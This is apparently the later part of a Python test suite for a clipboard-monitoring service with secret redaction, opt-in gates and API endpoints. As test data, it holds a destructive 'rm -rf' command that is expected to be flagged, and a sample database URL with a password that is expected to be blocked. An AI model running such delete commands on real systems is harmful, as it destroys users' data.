print("\n--- Scenario E: ctypes Win32 Reader Resilience ---")


class FakeClipboardApi:
    CF_UNICODETEXT = 13

    def __init__(self, *, open_ok=True, text_available=True, handle=1234,
                 lock_ptr=5678, text="hello from fake clipboard", raise_on_read=False,
                 raise_on_close=False, raise_on_unlock=False):
        self.open_ok = open_ok
        self.text_available = text_available
        self.handle = handle
        self.lock_ptr = lock_ptr
        self.text = text
        self.raise_on_read = raise_on_read
        self.raise_on_close = raise_on_close
        self.raise_on_unlock = raise_on_unlock
        self.calls = []

    def open_clipboard(self):
        self.calls.append("open")
        return self.open_ok

    def close_clipboard(self):
        self.calls.append("close")
        if self.raise_on_close:
            raise OSError("close failed")
        return True

    def is_text_available(self):
        self.calls.append("is_text")
        return self.text_available

    def get_text_handle(self):
        self.calls.append("get_data")
        return self.handle

    def global_lock(self, handle):
        self.calls.append("lock")
        return self.lock_ptr

    def global_unlock(self, handle):
        self.calls.append("unlock")
        if self.raise_on_unlock:
            raise OSError("unlock failed")
        return True

    def wstring_at(self, ptr):
        self.calls.append("read")
        if self.raise_on_read:
            raise OSError("read failed")
        return self.text


api_ok = FakeClipboardApi()
ok_read = cs.read_windows_clipboard(api=api_ok)
api_locked = FakeClipboardApi(open_ok=False)
locked_read = cs.read_windows_clipboard(api=api_locked)
api_nontext = FakeClipboardApi(text_available=False)
nontext_read = cs.read_windows_clipboard(api=api_nontext)
api_nohandle = FakeClipboardApi(handle=0)
nohandle_read = cs.read_windows_clipboard(api=api_nohandle)
api_nolock = FakeClipboardApi(lock_ptr=0)
nolock_read = cs.read_windows_clipboard(api=api_nolock)
api_read_error = FakeClipboardApi(raise_on_read=True)
read_error = cs.read_windows_clipboard(api=api_read_error)
api_unlock_error = FakeClipboardApi(raise_on_unlock=True, raise_on_close=True, text="still read")
unlock_error_read = cs.read_windows_clipboard(api=api_unlock_error)

check(
    "E1 Win32 reader returns CF_UNICODETEXT and always unlocks + closes in finally",
    ok_read == "hello from fake clipboard"
    and api_ok.calls[0] == "open"
    and api_ok.calls[-2:] == ["unlock", "close"]
    and "read" in api_ok.calls,
    str(api_ok.calls),
)

check(
    "E2 locked clipboard, non-text formats, missing handles and GlobalLock failures return None cleanly",
    locked_read is None
    and api_locked.calls == ["open"]
    and nontext_read is None
    and api_nontext.calls == ["open", "is_text", "close"]
    and nohandle_read is None
    and api_nohandle.calls == ["open", "is_text", "get_data", "close"]
    and nolock_read is None
    and api_nolock.calls == ["open", "is_text", "get_data", "lock", "close"],
    f"locked={api_locked.calls} nontext={api_nontext.calls} nohandle={api_nohandle.calls} nolock={api_nolock.calls}",
)

check(
    "E3 API exceptions return None and still close; unlock/close errors are swallowed",
    read_error is None
    and api_read_error.calls[-1] == "close"
    and "unlock" in api_read_error.calls
    and unlock_error_read == "still read"
    and api_unlock_error.calls[-1] == "close",
    f"read_error={api_read_error.calls} unlock_error={api_unlock_error.calls}",
)

check(
    "E4 reader uses CF_UNICODETEXT=13 with OpenClipboard/GetClipboardData/GlobalLock/CloseClipboard",
    "class _Win32ClipboardApi" in (BACKEND / "app" / "services" / "clipboard_service.py").read_text(encoding="utf-8")
    and cs._Win32ClipboardApi.CF_UNICODETEXT == 13,
)


# ==================== Scenario F: Double Gates ====================
print("\n--- Scenario F: Strict Double Gates & Loop ---")
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED=None, NEXUS_CLIPBOARD_TOAST=None)
default_off = (not cs.is_clipboard_watch_enabled()) and (not cs.is_clipboard_toast_enabled())
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="true", NEXUS_CLIPBOARD_TOAST="yes")
non_strict = (not cs.is_clipboard_watch_enabled()) and (not cs.is_clipboard_toast_enabled())
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="1", NEXUS_CLIPBOARD_TOAST="1")
strict_on = cs.is_clipboard_watch_enabled() and cs.is_clipboard_toast_enabled()
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0")
check(
    "F1 env flags default OFF and only the exact string '1' enables watcher/toast",
    default_off and non_strict and strict_on,
    f"default_off={default_off} non_strict={non_strict} strict_on={strict_on}",
)

reset()
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="1")
with Session() as db:
    cs.update_settings(db, {"enabled": True, "toast_enabled": True, "poll_interval_seconds": 7})
reader_calls = []
tick_notifications = []


def _reader():
    reader_calls.append(1)
    return TRACEBACK


def _notifier(*args):
    tick_notifications.append(args)
    return True


off_tick = asyncio.run(
    cs.clipboard_tick(Session, reader=_reader, notifier=_notifier,
                      app_name_provider=lambda: "Code.exe")
)
check(
    "F2 env gate OFF: tick does ZERO clipboard reads even when DB enabled + toast ON",
    off_tick["skipped"] is True
    and off_tick["skipped_reason"] == "env_disabled"
    and off_tick["reads"] == 0
    and reader_calls == []
    and tick_notifications == [],
    f"{off_tick} calls={len(reader_calls)}",
)

reset()
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="1", NEXUS_CLIPBOARD_TOAST="1")
reader_calls.clear()
db_off_tick = asyncio.run(
    cs.clipboard_tick(Session, reader=_reader, notifier=_notifier,
                      app_name_provider=lambda: "Code.exe")
)
check(
    "F3 DB gate OFF (default): env flag alone does ZERO clipboard reads",
    db_off_tick["skipped_reason"] == "db_disabled"
    and db_off_tick["reads"] == 0
    and reader_calls == []
    and tick_notifications == [],
    f"{db_off_tick} calls={len(reader_calls)}",
)

set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0")

reset()
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="1", NEXUS_CLIPBOARD_TOAST="0")
with Session() as db:
    cs.update_settings(db, {"enabled": True, "toast_enabled": True, "poll_interval_seconds": 7})
    ignored_tick = asyncio.run(
        cs.clipboard_tick(Session, reader=_reader, notifier=_notifier,
                          app_name_provider=lambda: "C:\\Program Files\\KeePass\\KeePass.exe")
    )
    reader_calls.clear()
    tick_notifications.clear()

    reader_error_tick = asyncio.run(
        cs.clipboard_tick(Session, reader=lambda: (_ for _ in ()).throw(OSError("clipboard boom")))
    )
    none_tick = asyncio.run(cs.clipboard_tick(Session, reader=lambda: None))
    stored_tick = asyncio.run(
        cs.clipboard_tick(Session, reader=_reader, notifier=_notifier,
                          app_name_provider=lambda: "Code.exe")
    )
    stored_event = stored_tick.get("event")
    after_count = db.query(ClipboardEvent).count()

check(
    "F4 ignored foreground app skips the read; reader errors/None are safe; valid read stores event",
    ignored_tick["skipped_reason"] == "ignored_app"
    and ignored_tick["reads"] == 0
    and reader_error_tick["skipped_reason"] == "reader_error"
    and reader_error_tick["reads"] == 1
    and none_tick["skipped_reason"] == "no_text"
    and none_tick["reads"] == 1
    and stored_tick["stored"] is True
    and stored_tick["reads"] == 1
    and stored_tick["poll_interval_seconds"] == 7
    and stored_event is not None
    and stored_event["kind"] == "python_traceback"
    and after_count == 1,
    f"ignored={ignored_tick.get('skipped_reason')} err={reader_error_tick.get('skipped_reason')} none={none_tick.get('skipped_reason')} stored={stored_tick.get('stored')}",
)

check(
    "F5 toast env gate OFF blocks notification even though DB toast_enabled is ON during tick",
    tick_notifications == [] and stored_tick["notified"] is False,
    str(tick_notifications),
)

set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0")


async def _loop_off_run():
    stop = asyncio.Event()
    calls = []

    def _loop_reader():
        calls.append(1)
        return TRACEBACK

    task = asyncio.create_task(
        cs.clipboard_loop(Session, stop, reader=_loop_reader, notifier=_notifier,
                          app_name_provider=lambda: "Code.exe", idle_sleep_seconds=0.02)
    )
    await asyncio.sleep(0.12)
    stop.set()
    await asyncio.wait_for(task, timeout=3)
    return len(calls)


async def _loop_on_run():
    stop = asyncio.Event()
    calls = []

    def _loop_reader():
        calls.append(1)
        return JS_ERROR + " tick"

    task = asyncio.create_task(
        cs.clipboard_loop(Session, stop, reader=_loop_reader, notifier=_notifier,
                          app_name_provider=lambda: "Code.exe", idle_sleep_seconds=0.02)
    )
    await asyncio.sleep(0.15)
    stop.set()
    await asyncio.wait_for(task, timeout=3)
    return len(calls)


reset()
with Session() as db:
    cs.update_settings(db, {"enabled": True, "poll_interval_seconds": 2})
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0")
loop_off_calls = asyncio.run(_loop_off_run())
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="1", NEXUS_CLIPBOARD_TOAST="0")
loop_on_calls = asyncio.run(_loop_on_run())
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0")
with Session() as db:
    loop_stored = db.query(ClipboardEvent).count()
check(
    "F6 clipboard_loop performs zero reads when env gate is OFF and polls when both gates are ON",
    loop_off_calls == 0 and loop_on_calls >= 1 and loop_stored == 1,
    f"off={loop_off_calls} on={loop_on_calls} stored={loop_stored}",
)


# ==================== Scenario G: API Endpoints ====================
print("\n--- Scenario G: /api/clipboard Endpoints ---")
api_app = FastAPI()
api_app.include_router(clipboard_routes.router)
api_app.dependency_overrides[get_db] = db_dep
client = TestClient(api_app)

reset()
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0")
r_settings = client.get("/api/clipboard/settings")
settings_body = r_settings.json()
check(
    "G1 GET /api/clipboard/settings returns OFF-by-default singleton settings",
    r_settings.status_code == 200
    and settings_body["enabled"] is False
    and settings_body["toast_enabled"] is False
    and settings_body["poll_interval_seconds"] == 5
    and settings_body["max_chars"] == 12000
    and settings_body["retention_hours"] == 24
    and "KeePass" in settings_body["ignored_apps"]
    and "1Password" in settings_body["ignored_apps"]
    and "Bitwarden" in settings_body["ignored_apps"],
    str(settings_body),
)

r_poll_bad = client.patch("/api/clipboard/settings", json={"poll_interval_seconds": 1})
r_poll_bad2 = client.patch("/api/clipboard/settings", json={"poll_interval_seconds": 61})
r_extra = client.patch("/api/clipboard/settings", json={"store_raw_text": True})
r_apps_bad = client.patch("/api/clipboard/settings", json={"ignored_apps": "KeePass"})
r_ok = client.patch("/api/clipboard/settings", json={
    "poll_interval_seconds": 9,
    "max_chars": 6000,
    "retention_hours": 12,
    "ignored_apps": ["KeePass", "keepass", "VaultApp"],
})
ok_body = r_ok.json()
check(
    "G2 PATCH /api/clipboard/settings validates bounds/extra fields (422) and persists valid updates",
    r_poll_bad.status_code == 422
    and r_poll_bad2.status_code == 422
    and r_extra.status_code == 422
    and r_apps_bad.status_code == 422
    and r_ok.status_code == 200
    and ok_body["poll_interval_seconds"] == 9
    and ok_body["max_chars"] == 6000
    and ok_body["retention_hours"] == 12
    and ok_body["ignored_apps"] == ["KeePass", "VaultApp"]
    and ok_body["enabled"] is False
    and ok_body["toast_enabled"] is False,
    f"{r_poll_bad.status_code}/{r_poll_bad2.status_code}/{r_extra.status_code}/{r_apps_bad.status_code}/{r_ok.status_code}",
)

# Guard: none of the API paths below may touch the real OS clipboard.
orig_reader = cs.read_windows_clipboard


def _forbidden_reader():
    raise AssertionError("OS clipboard must never be read by API analysis/diagnosis")


cs.read_windows_clipboard = _forbidden_reader
try:
    r_analyze_json = client.post("/api/clipboard/analyze", json={"text": JSON_INVALID})
    r_analyze = client.post("/api/clipboard/analyze", json={"text": TRACEBACK})
    analyze_body = r_analyze.json()
    r_events_after_dry = client.get("/api/clipboard/events")
    r_secret_analyze = client.post(
        "/api/clipboard/analyze", json={"text": f"oops {RAW_GROQ}", "save": False}
    )
    secret_analyze_body = r_secret_analyze.json()
    r_empty_analyze = client.post("/api/clipboard/analyze", json={"text": "   "})
    r_missing_text = client.post("/api/clipboard/analyze", json={})
    r_bad_payload = client.post("/api/clipboard/analyze", json={"text": "hi", "save": True, "extra": 1})
    r_events_after_dry2 = client.get("/api/clipboard/events")
    check(
        "G3 POST /api/clipboard/analyze works while watching OFF, save defaults false, secrets blocked",
        r_analyze.status_code == 200
        and r_analyze_json.status_code == 200
        and analyze_body["kind"] == "python_traceback"
        and analyze_body["saved"] is False
        and analyze_body["event"] is None
        and analyze_body["diagnostics"]["file"].endswith("core.py")
        and analyze_body["diagnostics"]["line"] == 17
        and r_analyze_json.json()["kind"] == "json_invalid"
        and r_analyze_json.json()["diagnostics"]["line"] == 3
        and r_events_after_dry.json()["events"] == []
        and r_secret_analyze.status_code == 200
        and secret_analyze_body["secret_detected"] is True
        and secret_analyze_body["has_secret"] is True
        and secret_analyze_body["redacted_preview"] is None
        and "groq_api_key" in secret_analyze_body["secret_labels"]
        and RAW_GROQ not in json.dumps(secret_analyze_body)
        and r_empty_analyze.status_code == 422
        and r_missing_text.status_code == 422
        and r_bad_payload.status_code == 422
        and r_events_after_dry2.json()["events"] == [],
        f"analyze={r_analyze.status_code} {analyze_body.get('kind')} events={len(r_events_after_dry2.json().get('events', []))} secret={r_secret_analyze.status_code}",
    )

    # save=true analysis + dedup
    r_save_py = client.post("/api/clipboard/analyze", json={"text": TRACEBACK, "save": True})
    py_event = r_save_py.json()["event"]
    r_save_py_dup = client.post("/api/clipboard/analyze", json={"text": TRACEBACK + "\n", "save": True})
    r_save_json = client.post("/api/clipboard/analyze", json={"text": JSON_VALID, "save": True})
    json_event = r_save_json.json()["event"]
    r_save_shell = client.post(
        "/api/clipboard/analyze", json={"text": "rm -rf /tmp/xyz", "save": True}
    )
    shell_event = r_save_shell.json()["event"]
    r_save_secret = client.post(
        "/api/clipboard/analyze", json={"text": f"database postgres://admin:TopSecretPw99@db/app", "save": True}
    )
    secret_event = r_save_secret.json()["event"]
    r_save_ignored = client.post(
        "/api/clipboard/analyze",
        json={"text": "vault note should be ignored", "source_app": "KeePass.exe", "save": True},
    )
    check(
        "G4 save=true stores classified events, dedups repeats, blocks secrets and skips ignored apps",
        r_save_py.status_code == 200
        and r_save_py.json()["saved"] is True
        and py_event["kind"] == "python_traceback"
        and py_event["status"] == "pending"
        and r_save_py_dup.json()["duplicate"] is True
        and r_save_py_dup.json()["saved"] is False
        and r_save_py_dup.json()["event"]["id"] == py_event["id"]
        and r_save_json.json()["event"]["kind"] == "json_valid"
        and r_save_shell.json()["event"]["kind"] == "shell_command"
        and "destructive_delete" in r_save_shell.json()["event"]["diagnostics"]["risk_flags"]
        and r_save_secret.json()["secret_detected"] is True
        and r_save_secret.json()["saved"] is True
        and secret_event["status"] == "blocked_secret"
        and secret_event["redacted_preview"] is None
        and "db_url_password" in secret_event["secret_labels"]
        and r_save_ignored.json()["saved"] is False
        and r_save_ignored.json()["skipped_reason"] == "ignored_app",
        f"py={r_save_py.status_code} dup={r_save_py_dup.json().get('duplicate')} secret={r_save_secret.status_code} ignored={r_save_ignored.json().get('skipped_reason')}",
    )

    r_events = client.get("/api/clipboard/events")
    events_body = r_events.json()
    r_kind_filter = client.get("/api/clipboard/events", params={"kind": "json_valid"})
    r_status_filter = client.get("/api/clipboard/events", params={"status": "blocked_secret"})
    r_limit = client.get("/api/clipboard/events", params={"limit": 2})
    r_bad_kind = client.get("/api/clipboard/events", params={"kind": "not_a_kind"})
    r_bad_status = client.get("/api/clipboard/events", params={"status": "nope"})
    check(
        "G5 GET /api/clipboard/events lists, filters by kind/status, limits, and rejects bad filters (422)",
        r_events.status_code == 200
        and events_body["total"] == 4
        and events_body["pending_count"] == 3
        and events_body["blocked_secret_count"] == 1
        and all(ev["redacted_preview"] is None for ev in events_body["events"] if ev["status"] == "blocked_secret")
        and r_kind_filter.status_code == 200
        and r_kind_filter.json()["total"] == 1
        and r_kind_filter.json()["events"][0]["id"] == json_event["id"]
        and r_status_filter.status_code == 200
        and r_status_filter.json()["total"] == 1
        and r_status_filter.json()["events"][0]["id"] == secret_event["id"]
        and r_limit.status_code == 200
        and r_limit.json()["total"] == 2
        and r_bad_kind.status_code == 422
        and r_bad_status.status_code == 422,
        f"events={events_body.get('total')} pending={events_body.get('pending_count')} blocked={events_body.get('blocked_secret_count')} kind={r_kind_filter.json().get('total')}",
    )

    r_fmt_ok = client.post(f"/api/clipboard/events/{json_event['id']}/format-json")
    r_fmt_py = client.post(f"/api/clipboard/events/{py_event['id']}/format-json")
    r_fmt_secret = client.post(f"/api/clipboard/events/{secret_event['id']}/format-json")
    r_fmt_missing = client.post("/api/clipboard/events/999999/format-json")
    fmt_body = r_fmt_ok.json()
    check(
        "G6 POST /events/{id}/format-json pretty-prints valid JSON; non-JSON/blocked -> 400, missing -> 404",
        r_fmt_ok.status_code == 200
        and fmt_body["event_id"] == json_event["id"]
        and fmt_body["redacted"] is True
        and "\n" in fmt_body["formatted_json"]
        and json.loads(fmt_body["formatted_json"])["nested"]["ok"] is True
        and r_fmt_py.status_code == 400
        and r_fmt_secret.status_code == 400
        and r_fmt_missing.status_code == 404,
        f"ok={r_fmt_ok.status_code} py={r_fmt_py.status_code} secret={r_fmt_secret.status_code} missing={r_fmt_missing.status_code}",
    )

    with Session() as db:
        captures_before = db.query(CaptureItem).count()
        docs_before = db.query(KnowledgeDocument).count()

    r_inbox = client.post(f"/api/clipboard/events/{py_event['id']}/save-inbox")
    inbox_body = r_inbox.json()
    r_inbox_again = client.post(f"/api/clipboard/events/{py_event['id']}/save-inbox")
    inbox_again_body = r_inbox_again.json()
    r_inbox_secret = client.post(f"/api/clipboard/events/{secret_event['id']}/save-inbox")
    r_inbox_missing = client.post("/api/clipboard/events/999999/save-inbox")

    with Session() as db:
        captures_after = db.query(CaptureItem).count()
        docs_after = db.query(KnowledgeDocument).count()
        capture_row = db.get(CaptureItem, inbox_body["capture"]["id"])
        capture_tags = json.loads(capture_row.tags_json)
        doc_row = db.get(KnowledgeDocument, inbox_body["capture"]["knowledge_doc_id"])
        stored_capture_content = capture_row.content or ""
        event_after_inbox = db.get(ClipboardEvent, py_event["id"])

    check(
        "G7 POST /events/{id}/save-inbox saves the REDACTED snippet into Inbox + Local RAG (idempotent)",
        r_inbox.status_code == 200
        and inbox_body["indexed"] is True
        and inbox_body["already_saved"] is False
        and inbox_body["event"]["status"] == "saved_to_inbox"
        and inbox_body["event"]["capture_id"] == inbox_body["capture"]["id"]
        and inbox_body["capture"]["source"] == "desktop"
        and capture_row is not None
        and capture_row.kind == "snippet"
        and "clipboard" in capture_tags
        and "python_traceback" in capture_tags
        and "ZeroDivisionError" in stored_capture_content
        and doc_row is not None
        and captures_after == captures_before + 1
        and docs_after == docs_before + 1
        and r_inbox_again.status_code == 200
        and inbox_again_body["already_saved"] is True
        and inbox_again_body["capture"]["id"] == inbox_body["capture"]["id"]
        and r_inbox_secret.status_code == 400
        and r_inbox_missing.status_code == 404
        and event_after_inbox is not None,
        f"inbox={r_inbox.status_code} indexed={inbox_body.get('indexed')} again={inbox_again_body.get('already_saved')} secret={r_inbox_secret.status_code} missing={r_inbox_missing.status_code}",
    )

    with Session() as db2:
        db2_capture_count = db2.query(CaptureItem).count()
        db2_doc_count = db2.query(KnowledgeDocument).count()
    check(
        "G8 blocked secret events never reach Inbox or RAG (capture/doc counts unchanged after 400)",
        r_inbox_secret.status_code == 400
        and db2_capture_count == captures_after
        and db2_doc_count == docs_after,
        f"captures={db2_capture_count}/{captures_after} docs={db2_doc_count}/{docs_after}",
    )

    r_diag = client.post(f"/api/clipboard/events/{py_event['id']}/diagnose")
    diag_body = r_diag.json()
    with Session() as db:
        bad_ev = cs.process_clipboard_snapshot(db, JSON_INVALID)["event"]
    r_diag_json = client.post(f"/api/clipboard/events/{bad_ev['id']}/diagnose")
    diag_json_body = r_diag_json.json()
    r_diag_secret = client.post(f"/api/clipboard/events/{secret_event['id']}/diagnose")
    r_diag_missing = client.post("/api/clipboard/events/999999/diagnose")
    check(
        "G9 POST /events/{id}/diagnose is deterministic/offline, never reads raw clipboard; blocked -> 400",
        r_diag.status_code == 200
        and diag_body["offline"] is True
        and diag_body["used_ai"] is False
        and diag_body["ai_explanation"] is None
        and diag_body["kind"] == "python_traceback"
        and diag_body["file"] == "C:\\project\\backend\\app\\core.py"
        and diag_body["line"] == 17
        and diag_body["exception_type"] == "ZeroDivisionError"
        and "ZeroDivisionError" in diag_body["diagnosis"]
        and any("core.py:17" in hint for hint in diag_body["hints"])
        and r_diag_json.status_code == 200
        and diag_json_body["kind"] == "json_invalid"
        and any("line 3, column 17" in hint for hint in diag_json_body["hints"])
        and r_diag_secret.status_code == 400
        and r_diag_missing.status_code == 404,
        f"diag={r_diag.status_code} offline={diag_body.get('offline')} hints={diag_body.get('hints')} secret={r_diag_secret.status_code}",
    )

    r_dismiss = client.post(f"/api/clipboard/events/{shell_event['id']}/dismiss")
    r_events_default = client.get("/api/clipboard/events")
    r_events_inc = client.get("/api/clipboard/events", params={"include_dismissed": "true"})
    r_dismiss_missing = client.post("/api/clipboard/events/999999/dismiss")
    default_ids = [ev["id"] for ev in r_events_default.json()["events"]]
    inc_ids = [ev["id"] for ev in r_events_inc.json()["events"]]
    check(
        "G10 POST /events/{id}/dismiss hides dismissed events unless include_dismissed=true",
        r_dismiss.status_code == 200
        and r_dismiss.json()["status"] == "dismissed"
        and shell_event["id"] not in default_ids
        and shell_event["id"] in inc_ids
        and r_dismiss_missing.status_code == 404,
        f"dismiss={r_dismiss.status_code} default={default_ids} inc={inc_ids}",
    )

    r_delete = client.delete(f"/api/clipboard/events/{bad_ev['id']}")
    r_delete_again = client.delete(f"/api/clipboard/events/{bad_ev['id']}")
    r_events_after_delete = client.get("/api/clipboard/events", params={"include_dismissed": "true"})
    after_delete_ids = [ev["id"] for ev in r_events_after_delete.json()["events"]]
    check(
        "G11 DELETE /events/{id} removes the event; repeating returns 404",
        r_delete.status_code == 200
        and r_delete.json() == {"deleted": True, "id": bad_ev["id"]}
        and r_delete_again.status_code == 404
        and bad_ev["id"] not in after_delete_ids
        and len(after_delete_ids) == 4,
        f"del={r_delete.status_code} again={r_delete_again.status_code} remaining={after_delete_ids}",
    )

    r_purge = client.post("/api/clipboard/purge")
    r_purge_again = client.post("/api/clipboard/purge")
    r_events_empty = client.get("/api/clipboard/events", params={"include_dismissed": "true"})
    r_settings_final = client.get("/api/clipboard/settings")
    check(
        "G12 POST /purge deletes all clipboard events but preserves settings and saved Inbox/RAG data",
        r_purge.status_code == 200
        and r_purge.json()["purged"] == 4
        and r_purge_again.json()["purged"] == 0
        and r_events_empty.json()["events"] == []
        and r_events_empty.json()["pending_count"] == 0
        and r_events_empty.json()["blocked_secret_count"] == 0
        and r_settings_final.json()["poll_interval_seconds"] == 9
        and r_settings_final.json()["enabled"] is False
        and r_settings_final.json()["toast_enabled"] is False,
        f"purged={r_purge.json()} again={r_purge_again.json()} events={len(r_events_empty.json().get('events', []))}",
    )

    with Session() as db:
        captures_post_purge = db.query(CaptureItem).count()
        docs_post_purge = db.query(KnowledgeDocument).count()
    check(
        "G13 purging clipboard events keeps the Inbox capture + RAG document created earlier",
        captures_post_purge == captures_after and docs_post_purge == docs_after
        and captures_post_purge == 1 and docs_post_purge == 1,
        f"captures={captures_post_purge} docs={docs_post_purge}",
    )
finally:
    cs.read_windows_clipboard = orig_reader


# ==================== Scenario H: Optional AI Enrichment Safety ====================
print("\n--- Scenario H: Optional AI Diagnosis Enrichment (Mocked) ---")
reset()


class FakeAiService:
    def __init__(self, fail=False):
        self.fail = fail
        self.calls = []

    def complete(self, messages):
        self.calls.append(messages)
        if self.fail:
            raise RuntimeError("offline")
        return "Mocked explanation based only on the redacted preview."


with Session() as db:
    ev = cs.process_clipboard_snapshot(db, JSON_INVALID)["event"]
    ev_id = ev["id"]

    # Default env (flag OFF): no AI attempt at all.
    set_env(NEXUS_CLIPBOARD_AI_DIAGNOSE="0")
    fake_off = FakeAiService()
    with patch("app.ai.openai_service.get_ai_service", return_value=fake_off):
        off_res = cs.diagnose_event(db, ev_id)

    # Flag ON + mocked AI service: receives ONLY the redacted stored preview.
    set_env(NEXUS_CLIPBOARD_AI_DIAGNOSE="1")
    fake_ok = FakeAiService()
    try:
        with patch("app.ai.openai_service.get_ai_service", return_value=fake_ok):
            ai_res = cs.diagnose_event(db, ev_id)
        fake_fail = FakeAiService(fail=True)
        with patch("app.ai.openai_service.get_ai_service", return_value=fake_fail):
            fallback_res = cs.diagnose_event(db, ev_id)
    finally:
        set_env(NEXUS_CLIPBOARD_AI_DIAGNOSE="0")

ai_user_messages = fake_ok.calls[0][1]["content"] if fake_ok.calls else ""
check(
    "H1 offline default never calls AI service (flag OFF)",
    off_res["offline"] is True and off_res["used_ai"] is False and fake_off.calls == [],
    str(off_res),
)
check(
    "H2 opt-in AI enrichment uses only the redacted preview and can fall back offline on error",
    ai_res["used_ai"] is True
    and ai_res["offline"] is False
    and "Mocked explanation" in (ai_res["ai_explanation"] or "")
    and len(fake_ok.calls) == 1
    and ai_user_messages == ev["redacted_preview"]
    and fallback_res["used_ai"] is False
    and fallback_res["offline"] is True
    and fallback_res["ai_explanation"] is None
    and fallback_res["diagnosis"] == off_res["diagnosis"],
    f"used_ai={ai_res.get('used_ai')} fallback={fallback_res.get('offline')}",
)


# ==================== Scenario I: Static Invariants & Real DB ====================
print("\n--- Scenario I: Static Privacy Invariants & Real DB Untouched ---")
service_source = (BACKEND / "app" / "services" / "clipboard_service.py").read_text(encoding="utf-8")
main_source = (BACKEND / "app" / "main.py").read_text(encoding="utf-8")
alerts_jsx = (PROJECT_ROOT / "frontend" / "src" / "pages" / "Alerts.jsx").read_text(encoding="utf-8")
api_js = (PROJECT_ROOT / "frontend" / "src" / "services" / "api.js").read_text(encoding="utf-8")

check(
    "I1 Win32 reader uses ctypes clipboard APIs with finally cleanup and NO subprocess/PowerShell loops",
    "ctypes" in service_source
    and "OpenClipboard" in service_source
    and "GetClipboardData" in service_source
    and "GlobalLock" in service_source
    and "CloseClipboard" in service_source
    and "import subprocess" not in service_source
    and "from subprocess" not in service_source
    and "subprocess.Popen" not in service_source
    and "subprocess.run" not in service_source
    and "subprocess.check_output" not in service_source
    and "subprocess.call" not in service_source
    and "Get-Clipboard" not in service_source
    and "os.system" not in service_source
    and "popen" not in service_source,
)

check(
    "I2 main.py wires ensure_clipboard_schema, router mount and env-gated clipboard_loop task",
    "ensure_clipboard_schema(engine)" in main_source
    and "app.include_router(clipboard.router)" in main_source
    and "if is_clipboard_watch_enabled():" in main_source
    and "clipboard_loop(SessionLocal, stop_event)" in main_source,
)

check(
    "I3 Alerts.jsx hosts Clipboard Watchman via segmented toggle with all required UI actions",
    "Clipboard Watchman" in alerts_jsx
    and "System Watchdog" in alerts_jsx
    and "Manual Paste Analyzer" in alerts_jsx
    and "NEXUS_CLIPBOARD_WATCH_ENABLED=1" in alerts_jsx
    and "NEXUS_CLIPBOARD_TOAST=1" in alerts_jsx
    and "Detected Events" in alerts_jsx
    and "Format JSON" in alerts_jsx
    and "Save to Inbox (RAG)" in alerts_jsx
    and "Copy Safe Preview" in alerts_jsx
    and "Diagnose" in alerts_jsx
    and "Dismiss" in alerts_jsx
    and "Delete" in alerts_jsx
    and "Purge All" in alerts_jsx
    and "ClipboardWatchman" in alerts_jsx,
)

check(
    "I4 api.js exposes every /clipboard API used by the UI",
    all(token in api_js for token in [
        '"/clipboard/settings"',
        '"/clipboard/analyze"',
        "clipboardEvents",
        "formatClipboardEventJson",
        "saveClipboardEventInbox",
        "diagnoseClipboardEvent",
        "dismissClipboardEvent",
        "deleteClipboardEvent",
        "purgeClipboardEvents",
    ]),
)


def _sha256(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(1024 * 1024), b""):
            h.update(chunk)
    return h.hexdigest().upper()


protected = {
    "backend/app/ai/openai_service.py": "299EDC",
    "backend/app/ai/agent_service.py": "6B63DF",
    "backend/app/ai/workflow_graph.py": "F4D573",
    "backend/app/automation/permissions.py": "5F7A92",
    "start_nexus.bat": "003E67",
    "stop_nexus.bat": "F2490A",
}
protected_now = {rel: _sha256(PROJECT_ROOT / rel) for rel in protected}
check(
    "I5 protected files remain byte-for-byte unchanged (SHA-256 prefixes)",
    all(protected_now[rel].startswith(prefix) for rel, prefix in protected.items()),
    str({rel: protected_now[rel][:6] for rel in protected}),
)

_real_db_stat_at_end = None
if REAL_DB.exists():
    _st_end = REAL_DB.stat()
    _real_db_stat_at_end = (_st_end.st_mtime_ns, _st_end.st_size)
check(
    "I6 real database/nexus.db was not modified by any Step 6 test",
    _real_db_stat_at_start == _real_db_stat_at_end,
    f"before={_real_db_stat_at_start} after={_real_db_stat_at_end}",
)

# Final safety: ensure env flags are left OFF for callers.
set_env(NEXUS_CLIPBOARD_WATCH_ENABLED="0", NEXUS_CLIPBOARD_TOAST="0", NEXUS_CLIPBOARD_AI_DIAGNOSE="0")

print(f"\nTOTAL: {passed} passed, {failed} failed")
sys.exit(0 if failed == 0 else 1)
